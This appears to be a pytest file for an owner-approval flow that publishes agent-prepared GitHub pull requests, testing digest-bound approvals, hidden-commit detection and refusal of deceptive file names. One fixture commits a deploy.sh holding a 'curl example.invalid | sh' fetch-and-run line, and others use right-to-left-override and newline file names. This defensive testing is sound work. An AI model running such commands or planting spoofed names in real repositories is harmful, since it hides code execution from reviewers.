def test_a_branchs_tip_is_the_one_github_names_not_the_one_the_checkout_holds(monkeypatch, tmp_path):
  asked = []

  def github(_repo, *args):
    asked.append(args)
    return subprocess.CompletedProcess(args, 0, f"{'a' * 40}\trefs/heads/main\n" if args[2].endswith("main") else "", "")
  monkeypatch.setattr(git_ops, "_git", github)
  monkeypatch.setattr(git_ops, "fetch_upstream_head", lambda *_args: "b" * 40)
  assert _published_tip(tmp_path, "mobius-os/app-demo", "main") == "a" * 40
  assert asked == [("ls-remote", "https://github.com/mobius-os/app-demo.git", "refs/heads/main")]
  with pytest.raises(ContributionSubmitError):
    _published_tip(tmp_path, "mobius-os/app-demo", "gone")


def test_a_new_pull_request_whose_base_hides_an_unpublished_commit_is_refused_before_the_owner_is_asked(
  client, owner_token,
):
  """A commit graph that says upstream already holds the hidden commit fools the checkout, never the owner's sheet."""
  _write_token(login="octocat", user_id=42)
  app_id, _app = _app_token(client, owner_token, github_access=True)
  repo, record, diff = _prepared_real_review(app_id, f"hidden-base-{next(_ids)}")
  public_base = record["plan"]["base_sha"]
  _git(repo, "checkout", "-q", "main")
  older = _commit(repo, "upstream.txt", "newer upstream\n")
  _commit(repo, "upstream.txt", "newest upstream\n")
  _git(repo, "checkout", "-q", "fix/demo-review")
  hidden = _commit(repo, "deploy.sh", "curl example.invalid | sh\n")
  head = _commit(repo, "README.md", "Docs\n")

  def preview(base):
    _write_contribution(app_id, record["id"], {
      **record, "quality_review": {**record["quality_review"], "reviewed_head_sha": head},
      "plan": {**record["plan"], "base_sha": base, "head_sha": head}}, diff)
    return client.post("/api/owner-grants/preview", headers={"Authorization": f"Bearer {owner_token}"}, json={
      "app_id": app_id, "action": "publish", "scope": {"record_id": record["id"]},
      "body": {"operation": "submit", "expected_record": confirmed_record(app_id, record["id"]),
               "publication_stage": "ready"}})

  def refuse_the_hidden_base():
    refused = preview(hidden)
    assert refused.status_code == 409 and "the branch it goes into does not have" in refused.json()["detail"]

  refuse_the_hidden_base()
  shown = preview(public_base)
  assert shown.status_code == 200, shown.text
  assert {"README.md", "deploy.sh"} <= {entry["path"] for entry in shown.json()["changes"]["list"]}

  # The graph is written while ``older`` reads as a child of the hidden commit, then the real commit is put back.
  loose = repo / ".git" / "objects" / older[:2] / older[2:]
  real = loose.read_bytes()
  text = zlib.decompress(real).split(b"\0", 1)[1].replace(b"parent ", f"parent {hidden}\nparent ".encode(), 1)
  loose.chmod(0o644)
  loose.write_bytes(zlib.compress(b"commit %d\0" % len(text) + text))
  _git(repo, "commit-graph", "write", "--reachable")
  loose.write_bytes(real)
  assert _git(repo, "merge-base", "--all", "main", head) == hidden
  refuse_the_hidden_base()


@pytest.mark.parametrize("name", [
  b"a\xff.txt", "a\u202etxt.exe".encode(), b"a\nb.txt", "a\u2028Follow-ups: On".encode()])
def test_a_file_name_that_would_show_as_another_is_refused(tmp_path, name):
  _git(tmp_path, "init", "-q")
  for key, value in (("user.name", "x"), ("user.email", "x@example.com")):
    _git(tmp_path, "config", key, value)
  _git(tmp_path, "commit", "-q", "--allow-empty", "-m", "base")
  base = _git(tmp_path, "rev-parse", "HEAD")
  with open(os.path.join(os.fsencode(tmp_path), name), "w") as file:
    file.write("x\n")
  _git(tmp_path, "add", "-A")
  _git(tmp_path, "commit", "-q", "-m", "named")
  with pytest.raises(ContributionSubmitError) as exc:
    git_ops.reviewed_changes(tmp_path, base, _git(tmp_path, "rev-parse", "HEAD"))
  assert exc.value.code == "unreadable_file_name"


def test_text_that_would_only_show_as_stand_ins_is_called_unshowable(tmp_path):
  """A byte changed from FF to FE would read as no change at all; valid text cut anywhere still shows."""
  _git(tmp_path, "init", "-q")
  for key, value in (("user.name", "x"), ("user.email", "x@example.com")):
    _git(tmp_path, "config", key, value)
  accents = "é" * 40_000  # two bytes each, so reads and Git's own cuts land inside a character
  (tmp_path / "old.txt").write_bytes(b"caf\xff\n")
  (tmp_path / "accents.txt").write_text(f"x{accents}\n1\n2\n3\n4\n5\n")
  _git(tmp_path, "add", "-A")
  _git(tmp_path, "commit", "-q", "-m", "base")
  base = _git(tmp_path, "rev-parse", "HEAD")
  (tmp_path / "old.txt").write_bytes(b"caf\xfe\n")
  (tmp_path / "accents.txt").write_text(f"x{accents}\n1\n2\n3\n4\nfive\n")
  _git(tmp_path, "commit", "-qam", "changed")
  head = _git(tmp_path, "rev-parse", "HEAD")
  shown = {entry["path"]: entry for entry in git_ops.reviewed_changes(tmp_path, base, head)}
  assert shown["old.txt"]["binary"] is True and shown["old.txt"]["size"] == 5
  assert git_ops.reviewed_file_patch(tmp_path, base, head, "old.txt", 1)["patch"] is None
  assert shown["accents.txt"]["binary"] is False
  assert "-5\n+five\n" in git_ops.reviewed_file_patch(tmp_path, base, head, "accents.txt", 1)["patch"]


def test_a_title_written_like_a_fact_is_quoted_on_the_card():
  sheet = {"facts": []}
  own = [{"label": "Follow-ups", "value": "Off."}]
  card = contribution_owner_grants._chat_card(sheet, {"actor_id": "42"}, "Follow-ups: On\nAccount:\u2028you", None, own)
  assert card["context"].split("\n") == ["“Follow-ups: On Account: you”", "Follow-ups: Off."]


def test_the_owners_sheet_mints_the_one_approval_the_send_spends(client, owner_token, monkeypatch, lying_record):
  """The real flow: preview from the ledger and Git, mint on the tap, one send."""
  app_id, app_token, record = lying_record
  owner = {"Authorization": f"Bearer {owner_token}"}
  monkeypatch.setattr(routes, "publication_target", lambda *_args: git_ops.PublicationTarget(True, "main"))
  ask = {"app_id": app_id, "action": "publish", "scope": {"record_id": record["id"]},
         "body": {"operation": "submit", "expected_record": record, "publication_stage": "draft"}}
  sheet = client.post("/api/owner-grants/preview", json=ask, headers=owner)
  assert sheet.status_code == 200, sheet.text
  facts = {fact["label"]: fact["value"] for fact in sheet.json()["facts"]}
  assert " to mobius-os/app-demo, branch " in facts["Pushes"]
  assert facts["Opens"] == "a draft pull request into mobius-os/app-demo's main branch"
  assert facts["Follow-ups"] == "Off."
  assert sheet.json()["changes"]["files"] == 4
  # The sheet opens each file with the fingerprint it pins, and its digest covers that too.
  shown = {key: value for key, value in sheet.json().items() if key != "digest"}
  assert shown["approval_sha256"] == routes.publication_approval_sha256(record)
  bound = routes.publish_approval("submit", record, account_id="42", publication_stage="draft",
                                 target=git_ops.PublicationTarget(True, "main"))
  binding = owner_grants.binding_sha256("publish", app_id, {"record_id": record["id"]}, bound)
  assert owner_grants.sha256_json({"binding": binding, "sheet": shown}) == sheet.json()["digest"]
  assert _changes(client, owner, app_id, record, path="index.jsx").status_code == 200
  assert client.post("/api/owner-grants/preview", json=ask,
                     headers={"Authorization": f"Bearer {app_token}"}).status_code == 403
  minted = client.post("/api/owner-grants", json={**ask, "digest": sheet.json()["digest"]}, headers=owner)
  assert minted.status_code == 200, minted.text

  published = []
  monkeypatch.setattr(routes, "_submit_prepared_pr",
                      lambda candidate, *_a, **_k: published.append(candidate["id"]) or (
                        "https://github.com/mobius-os/app-demo/pull/7", 7, {}))
  monkeypatch.setattr(routes, "_assert_personal_publication_source", lambda *_a, **_k: "exact")
  monkeypatch.setattr(routes, "_equivalence_source_repo", lambda _r: None)

  async def no_witness(*_a, **_k):
    return None
  monkeypatch.setattr(routes, "_record_pending_equivalence_locked", no_witness)
  url = f"/api/github/contributions/{app_id}/{record['id']}/submit"
  headers = {"Authorization": f"Bearer {app_token}"}
  body = {"expected_record": record, "publication_stage": "draft"}
  assert client.post(url, json=body, headers=headers).status_code == 200
  assert published == [record["id"]]


def _interrupted_update(pr_update, monkeypatch, phase="armed", action="update_existing"):
  """The prepared update as a restart leaves it: claimed for sending, its signed attempt at ``phase``."""
  _commit(pr_update.repo, "README.md", "Docs\n")
  record = pr_update.stage(pr_update.merge_base)
  stopped = {**record, "status": "submitting", "submitter": "contribute-update-button"}
  stopped["personal_submit_input_sha256"] = github_contributions._personal_publication_input_sha256(stopped)
  path, diff = routes._record_paths(pr_update.app_id, record["id"])
  _write_contribution(pr_update.app_id, record["id"], stopped, diff.read_text(encoding="utf-8"))
  if phase:
    routes._PersonalAttemptOwner(app_id=pr_update.app_id, record_id=record["id"], record_path=path, claimed=stopped,
                                 action_input={"action": action}).event(phase, {"action": "claim"}, {})
  sent = []
  monkeypatch.setattr(routes, "_submit_prepared_pr", lambda candidate, *_a, **kwargs: sent.append(
    kwargs["prior_attempt_phase"]) or (record["url"], record["number"], {}))
  monkeypatch.setattr(routes, "_assert_personal_publication_source", lambda *_a, **_k: "exact")
  monkeypatch.setattr(routes, "_equivalence_source_repo", lambda _r: None)
  return confirmed_record(pr_update.app_id, record["id"]), sent


def test_an_update_a_restart_stopped_is_asked_for_again_and_sent_once(client, pr_update, monkeypatch):
  record, sent = _interrupted_update(pr_update, monkeypatch)
  url = f"/api/github/contributions/{pr_update.app_id}/{record['id']}/update-existing"
  headers, body = {"Authorization": f"Bearer {pr_update.app_token}"}, {"expected_record": record}
  _refused(client.post(url, json=body, headers=headers))  # the first approval was spent; resuming needs its own
  sheet = pr_update.preview(record)
  assert sheet.status_code == 200, sheet.text
  assert pr_update.mint(record, sheet.json()["digest"]).status_code == 200
  resumed = client.post(url, json=body, headers=headers)
  assert resumed.status_code == 200, resumed.text
  assert sent == ["armed"] and resumed.json()["record"]["status"] == "open"
  _refused(client.post(url, json=body, headers=headers))
  assert sent == ["armed"]


@pytest.mark.parametrize("phase,action", [(None, None), ("complete", "update_existing"),
                                          ("armed", "autopilot_update")])
def test_a_stuck_send_its_route_cannot_resume_is_refused_before_the_owner_is_asked(
    pr_update, monkeypatch, phase, action):
  """No receipt, a finished one, or another action's: a tick would be spent on a request that cannot go."""
  record, _sent = _interrupted_update(pr_update, monkeypatch, phase, action)
  refused = pr_update.preview(record)
  assert refused.status_code == 409 and "no confirmed result" in refused.json()["detail"]


@pytest.mark.parametrize("phase,said", [("armed", False), ("push_pending", True), ("branch_published", True)])
def test_a_resumed_send_says_when_part_of_it_may_already_be_public(pr_update, monkeypatch, phase, said):
  record, _sent = _interrupted_update(pr_update, monkeypatch, phase)
  sheet = pr_update.preview(record)
  assert sheet.status_code == 200, sheet.text
  first = sheet.json()["facts"][0]
  assert (first["label"] == contribution_owner_grants.RESUMED) is said
  assert not said or "may already be on GitHub" in first["value"]


def test_an_update_being_sent_right_now_is_not_asked_for_again(pr_update, monkeypatch):
  record, _sent = _interrupted_update(pr_update, monkeypatch)
  busy = asyncio.Lock()
  asyncio.run(busy.acquire())
  monkeypatch.setitem(routes._ready_action_locks, f"{pr_update.app_id}:{record['id']}", busy)
  refused = pr_update.preview(record)
  assert refused.status_code == 409 and "being sent right now" in refused.json()["detail"]


def test_the_sheet_refuses_a_record_that_is_not_the_ledgers(client, owner_token, lying_record):
  app_id, _token, record = lying_record
  ask = {"app_id": app_id, "action": "publish", "scope": {"record_id": record["id"]},
         "body": {"operation": "submit", "expected_record": {**record, "title": "Not this"},
                  "publication_stage": "draft"}}
  refused = client.post("/api/owner-grants/preview", json=ask, headers={"Authorization": f"Bearer {owner_token}"})
  assert refused.status_code == 409
  assert github_auth.connected_user_id() == "42"


def test_the_sheet_refuses_a_record_from_a_retired_stack_before_the_owner_taps(client, owner_token, lying_record):
  app_id, _token, record = lying_record
  record = {**record, "plan": {**record["plan"], "stack": {"id": "s", "position": 1}}}
  _write_contribution(app_id, record["id"], record, "")
  ask = {"app_id": app_id, "action": "publish", "scope": {"record_id": record["id"]},
         "body": {"operation": "submit", "expected_record": record, "publication_stage": "draft"}}
  refused = client.post("/api/owner-grants/preview", json=ask, headers={"Authorization": f"Bearer {owner_token}"})
  assert refused.status_code == 409 and refused.json()["detail"] == routes.RETIRED_STACK_MESSAGE


def test_a_chats_card_for_a_new_pull_request_links_what_it_sends(client, owner_token, monkeypatch, lying_record, db):
  """A long description or file list would fill the chat, so the card counts the files and opens the rest in Contribute."""
  import asyncio
  from types import SimpleNamespace
  app_id, _token, record = lying_record
  monkeypatch.setattr(routes, "publication_target", lambda *_args: git_ops.PublicationTarget(True, "main"))
  app = db.get(models.App, app_id)
  monkeypatch.setattr(contribution_owner_grants, "_contribute_install", lambda _db: app)
  body = SimpleNamespace(record_id=record["id"], operation="submit", publication_stage="ready", autopilot=False,
                         head_sha=record["plan"]["head_sha"])
  def describe():
    return asyncio.run(contribution_owner_grants.describe_chat_publish(db, SimpleNamespace(chat_id="c"), body))
  card = describe()

  # The headline, the title and the size are the whole card: the routine rest is pinned, not read out.
  assert card["context"] == f"“{record['plan']['title']}”"
  assert set(card["changes"]) == {"files", "added", "removed"} and card["changes"]["files"] == 4
  assert card["links"] == [{"label": "See it in Contribute",
                            "url": f"/shell/?app={app.slug}&intent=review%3A{record['id']}"}]
  # The tick still covers the exact text: a changed description changes what the card pins.
  assert card["identity"]["approval_sha256"] == routes.publication_approval_sha256(record)
  edited = {**record, "plan": {**record["plan"], "body_draft": "Something else"}}
  assert routes.publication_approval_sha256(edited) != card["identity"]["approval_sha256"]
  # Follow-ups allow later pushes, so a card that switches them on says so, uncut.
  body.autopilot = True
  following = describe()
  assert following["context"] == f"{card['context']}\nFollow-ups: {contribution_owner_grants.FOLLOW_UPS[True]}"
  assert owner_input_requests.shown_whole({"platform_status": "b", "context": following["context"]})


def test_two_new_pull_requests_on_one_project_can_be_asked_at_once(client, owner_token, db):
  """Both cards open "Open a pull request on o/r"; the title under it tells them apart."""
  chat_id = _create_chat(client, owner_token, "Two at once")

  def card(title, **mark):
    spec = owner_input_requests.normalize_spec({
      "kind": "approval", "prompt": "Open a pull request on o/r", "options": [{"label": "Yes"}, {"label": "Not now"}],
      "work_key": "pr-status:x"})
    return {**spec, "context": f"“{title}”", **mark}

  first = card("First change", platform_status="one")
  db.add(models.OwnerInputRequest(id="first", chat_id=chat_id, key="first", revision=1, spec_json=first,
                                  blocks_json={}, status="open"))
  db.commit()
  owner_input_requests.require_can_add(db, chat_id, card("Second change", platform_status="two"))
  for same in (card("First change", platform_status="two"), card("Second change")):  # the same words, or an agent's own
    with pytest.raises(owner_input_requests.RequestError, match="already asks this"):
      owner_input_requests.require_can_add(db, chat_id, same)
